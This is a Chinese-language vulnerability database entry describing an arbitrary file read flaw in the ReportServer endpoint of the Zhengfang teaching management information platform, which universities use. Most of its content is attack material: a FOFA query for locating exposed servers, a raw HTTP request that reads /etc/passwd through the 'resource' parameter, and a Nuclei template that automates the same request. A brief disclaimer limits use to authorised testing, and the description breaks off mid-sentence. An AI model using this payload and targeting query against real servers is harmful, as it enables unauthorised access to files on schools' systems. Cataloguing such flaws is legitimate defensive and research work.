---
title: 正方教学管理信息服务平台ReportServer存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 正方教学管理信息服务平台
published: '2024-03-16'
poc: Public
language: http
source: https://github.com/wy876/POC/assets/139549762/97cb775c-c793-4384-9205-e718ea321f57)
biupoc_url: https://poc.biu.life/ti/4-nOPgjgYTR8uheixdxHTSTfyRIVJrh8WmruSbj7HvNloenA5cRk2nmysVssEXxK0giZRls3McaZPXM28OyOCAnbKENWFa6tn99vQKVFYaOZR78tfM3n-VAHK9OXOkU2QAjH-wkXKJwQ
references:
- https://www.ddpoc.com/DVB-2024-6436.html
---

# 正方教学管理信息服务平台ReportServer存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4-nOPgjgYTR8uheixdxHTSTfyRIVJrh8WmruSbj7HvNloenA5cRk2nmysVssEXxK0giZRls3McaZPXM28OyOCAnbKENWFa6tn99vQKVFYaOZR78tfM3n-VAHK9OXOkU2QAjH-wkXKJwQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：正方教学管理信息服务平台
- **收录日期**：2024-03-16
- **PoC 状态**：Public

## 描述

正方教学管理信息服务平台以培养、运行、保障、监控为主线，实现教务工作事务性管理和战略性管理的相互叠加，满足学校培养过程管理、教学质量检查、教学工作评价、教学业绩评价、教学改革发展等战略性需求。正方教学管理信息服务平台ReportServer存在任意文件读取漏洞，攻击者可通过该漏洞获取服务器

## PoC

```http
## 正方教学管理信息服务平台ReportServer存在任意文件读取漏洞



## fofa

```

body="正方软件股份有限公司" && title="教学管理信息服务平台"

```



## poc

```

GET /WebReport/ReportServer?op=resource&resource=/etc/passwd&i18n=true HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36

Content-Length: 0



```

![b211abfd216e9904485e663877a1e747](https://github.com/wy876/POC/assets/139549762/97cb775c-c793-4384-9205-e718ea321f57)



## Nuclei脚本

```

id: zfjxgl-reportserver-anyfileread



info:

  name: zfjxgl-reportserver-anyfileread

  author: xxxx

  severity: high



http:

  - raw:

    - | 

      GET /WebReport/ReportServer?op=resource&resource=/etc/passwd&i18n=true HTTP/1.1

      Host: {{Hostname}}

      Content-Type: text/plain

      Connection: close



    matchers:

      - type: dsl

        dsl:

         - status_code==200 && contains_all(body,"root")



```
```

独立文件：[`pocs/2024/2024_正方教学管理信息服务平台reportserver存在任意文件读取漏洞.http`](../../pocs/2024/2024_正方教学管理信息服务平台reportserver存在任意文件读取漏洞.http)


## 参考链接

- 来源：https://github.com/wy876/POC/assets/139549762/97cb775c-c793-4384-9205-e718ea321f57)
- https://www.ddpoc.com/DVB-2024-6436.html
